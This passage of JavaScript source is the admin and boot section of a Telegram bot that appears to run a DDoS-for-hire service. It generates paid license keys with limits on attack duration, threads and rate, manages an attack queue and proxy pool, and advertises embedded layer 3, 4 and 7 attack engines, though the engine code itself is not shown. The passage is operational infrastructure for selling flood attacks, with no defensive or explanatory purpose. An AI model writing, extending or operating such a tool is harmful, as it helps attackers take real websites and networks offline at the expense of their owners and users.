    if (data === 'adm_gen_license') { userState.set(chatId, { step: 'adm_lic_days', data: {} }); return edit('📅 Duration (days):', null); }

    if (data === 'adm_licenses') {
        const keys = Object.keys(licenses);
        if (!keys.length) return edit('No licenses.', adminMenuKeyboard());
        let txt = '📋 *Licenses (last 10)*\n\n';
        keys.slice(-10).forEach(k => {
            const l = licenses[k];
            const badge = l.isReferralReward ? '🎁 ' : '';
            txt += `${badge}\`${k}\`\n📅 ${l.durationDays}d | 👥 ${l.usedCount}/${l.maxUses === 9999 ? '∞' : l.maxUses} | 📊 ${l.dailyLimit ?? 5}/day\n` +
                   `⚡ ${licMaxThreads(l)}t | 🚀 ${licMaxRate(l)}r\n\n`;
        });
        return edit(txt, adminMenuKeyboard());
    }

    if (data === 'adm_stop_all') {
        let n = 0;
        for (const a of activeAttacks.values()) { try { if (a.proc) a.proc.kill('SIGKILL'); n++; } catch {} }
        return ans(`🛑 Stopped ${n}`);
    }

    if (data === 'adm_clear_queue') {
        const n = attackQueue.length;
        attackQueue.length = 0;
        return ans(`🗑 Cleared ${n} queued attacks.`);
    }

    if (data === 'adm_proxies_add') { userState.set(chatId, { step: 'adm_proxies', data: { mode: 'add' } }); return edit('➕ *Add Proxies*\n\nSend `host:port` lines or .txt file.', null); }
    if (data === 'adm_proxies_replace') { userState.set(chatId, { step: 'adm_proxies', data: { mode: 'replace' } }); return edit('♻️ *Replace Proxies*\n\n⚠️ Wipes pool. Send .txt or text.', null); }

    if (data === 'adm_proxies_count') {
        let count = 0, size = 0;
        try {
            const raw = fs.readFileSync(FILES.proxies, 'utf8');
            count = raw.split('\n').map(l => l.trim()).filter(Boolean).length;
            size = Buffer.byteLength(raw);
        } catch {}
        return edit(`📈 Proxies: *${count}* (${(size/1024).toFixed(2)} KB)`, adminMenuKeyboard());
    }

    if (data === 'adm_broadcast') { userState.set(chatId, { step: 'adm_broadcast', data: {} }); return edit('📢 Send broadcast:', null); }

    if (data === 'adm_ban')       { userState.set(chatId, { step: 'adm_ban', data: {} }); return edit('🚫 User ID:', null); }
    if (data === 'adm_unban')     { userState.set(chatId, { step: 'adm_unban', data: {} }); return edit('✅ User ID:', null); }
    if (data === 'adm_reset_cd')  { userState.set(chatId, { step: 'adm_reset_cd', data: {} }); return edit('♻️ User ID:', null); }
    if (data === 'adm_add_admin') { userState.set(chatId, { step: 'adm_add_admin', data: {} }); return edit('👤 User ID:', null); }
    if (data === 'adm_rm_admin')  { userState.set(chatId, { step: 'adm_rm_admin', data: {} }); return edit('🗑 User ID:', null); }
    if (data === 'adm_edit_license') { userState.set(chatId, { step: 'adm_edit_license_key', data: {} }); return edit('✏️ Send license key:', null); }

    if (data.startsWith('edit_')) {
        const parts = data.split('_');
        const field = parts[1];
        const key = parts.slice(2).join('_');
        if (!licenses[key]) return ans('Not found');
        if (field === 'delete') {
            delete licenses[key];
            for (const [uid, u] of Object.entries(users)) {
                if (u.licenseKey === key) { u.licenseKey = null; u.expiresAt = null; }
            }
            saveJSON(FILES.licenses, licenses); saveJSON(FILES.users, users);
            userState.delete(chatId);
            return edit(`🗑 \`${key}\` deleted.`, adminMenuKeyboard());
        }
        const prompts = {
            days: `📅 New days (1-3650):`, uses: `👥 New activations (1-99999, 9999=∞):`,
            daily: `📊 New daily (1-1000):`, cooldown: `⏳ New CD (0-86400):`,
            concurrent: `🧵 New concurrent (1-10):`, atkdur: `⏱ New max dur (1-${CONFIG.MAX_ATTACK_DURATION}):`,
            threads: `⚡ New max threads (1-${CONFIG.HARD_MAX_THREADS}):`, rate: `🚀 New max rate (1-${CONFIG.HARD_MAX_RATE}):`,
        };
        if (!prompts[field]) return ans('Unknown');
        userState.set(chatId, { step: 'adm_edit_value', data: { key, field } });
        return edit(prompts[field], null);
    }

    if (data.startsWith('lic_uses_')) {
        const st = userState.get(chatId);
        if (!st || st.step !== 'adm_lic_uses') return ans('Expired');
        st.data.uses = data === 'lic_uses_inf' ? 9999 : parseInt(data.replace('lic_uses_', ''));
        st.step = 'adm_lic_daily';
        return edit('📊 Daily limit (1-1000):', null);
    }

    if (data.startsWith('tier_atk_')) {
        const st = userState.get(chatId);
        if (!st || st.step !== 'adm_lic_atkdur') return ans('Expired');
        st.data.maxAttackDuration = parseInt(data.replace('tier_atk_', ''));
        st.step = 'adm_lic_threads';
        return edit(`⚡ Max threads (1-${CONFIG.HARD_MAX_THREADS}):`, tierKeyboard('threads'));
    }
    if (data.startsWith('tier_thr_')) {
        const st = userState.get(chatId);
        if (!st || st.step !== 'adm_lic_threads') return ans('Expired');
        st.data.maxThreads = parseInt(data.replace('tier_thr_', ''));
        st.step = 'adm_lic_rate';
        return edit(`🚀 Max rate (1-${CONFIG.HARD_MAX_RATE}):`, tierKeyboard('rate'));
    }
    if (data.startsWith('tier_rate_')) {
        const st = userState.get(chatId);
        if (!st || st.step !== 'adm_lic_rate') return ans('Expired');
        const r = parseInt(data.replace('tier_rate_', ''));
        const key = genLicenseKey();
        licenses[key] = {
            key, durationDays: st.data.days, maxUses: st.data.uses,
            dailyLimit: st.data.dailyLimit, cooldownSeconds: st.data.cooldownSeconds,
            maxConcurrent: st.data.maxConcurrent, maxAttackDuration: st.data.maxAttackDuration,
            maxThreads: st.data.maxThreads, maxRate: r,
            usedCount: 0, usedBy: [], createdAt: now(),
            expiresAt: now() + 365 * DAY, createdBy: userId,
        };
        saveJSON(FILES.licenses, licenses);
        stats.totalLicenses = (stats.totalLicenses || 0) + 1;
        saveJSON(FILES.stats, stats);
        userState.delete(chatId);
        return edit(
            `✅ *License created*\n\n🔑 \`${key}\`\n\n📅 ${st.data.days}d | 👥 ${st.data.uses === 9999 ? '∞' : st.data.uses}\n` +
            `📊 ${st.data.dailyLimit}/day | ⏳ ${st.data.cooldownSeconds}s | 🧵 ${st.data.maxConcurrent}\n` +
            `⏱ ${st.data.maxAttackDuration}s | ⚡ ${st.data.maxThreads}t | 🚀 ${r}r`,
            adminMenuKeyboard());
    }
});

// ─── QUEUE TICK ───
setInterval(() => {
    if (attackQueue.length === 0) return;
    if (now() < queueLockedUntil) return;
    if (activeAttacks.size >= CONFIG.MAX_CONCURRENT_ATTACKS) return;
    drainQueue();
}, 3000);

// ─── SHUTDOWN ───
function shutdown(sig) {
    console.log(`\n[${sig}] Shutdown…`);
    for (const a of activeAttacks.values()) { try { if (a.proc) a.proc.kill('SIGKILL'); } catch {} }
    process.exit(0);
}
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('SIGTERM', () => shutdown('SIGTERM'));

// ─── BOOT ───
bot.sendMessage(CONFIG.OWNER_ID,
    `✅ *${esc(CONFIG.BOT_NAME)} Bot Online (v3 — single-file)*\n\n` +
    `👨‍💻 Dev: ${esc(CONFIG.DEV_TAG)}\n📢 Channel: [@L7APEXNETWORK](https://t.me/L7APEXNETWORK)\n\n` +
    `⛔ Blacklist: ${blacklist.length} patterns\n👥 Users: ${Object.keys(users).length} | 🔑 Licenses: ${Object.keys(licenses).length}\n` +
    `⚡ Mode: *Serial* (1 active attack)\n⏱ Gap: ${CONFIG.QUEUE_GAP_MS/1000}s\n` +
    `🌐 Engines: L7 (13) · L4 (6) · L3 (5) — all embedded\n💾 RAM: ${freeMemMB()}MB free`,
    { parse_mode: 'Markdown', disable_web_page_preview: true }
).catch(() => {});

process.on('uncaughtException', e => console.error('[uncaught]', e.message));
process.on('unhandledRejection', e => console.error('[rejection]', (e && e.message) || e));

console.log(`⚡ ${CONFIG.BOT_NAME} Bot v3 started. Owner: ${CONFIG.OWNER_ID}`);
console.log(`   Dev: ${CONFIG.DEV_TAG}`);
console.log(`   Channel: @L7APEXNETWORK (permanent force-join)`);
console.log(`   Methods: ${Object.keys(METHODS).length} embedded (L7/L4/L3)`);
console.log(`   Mode: SERIAL (1 active attack globally)`);
console.log(`   Free RAM: ${freeMemMB()} MB`);

} // end startBot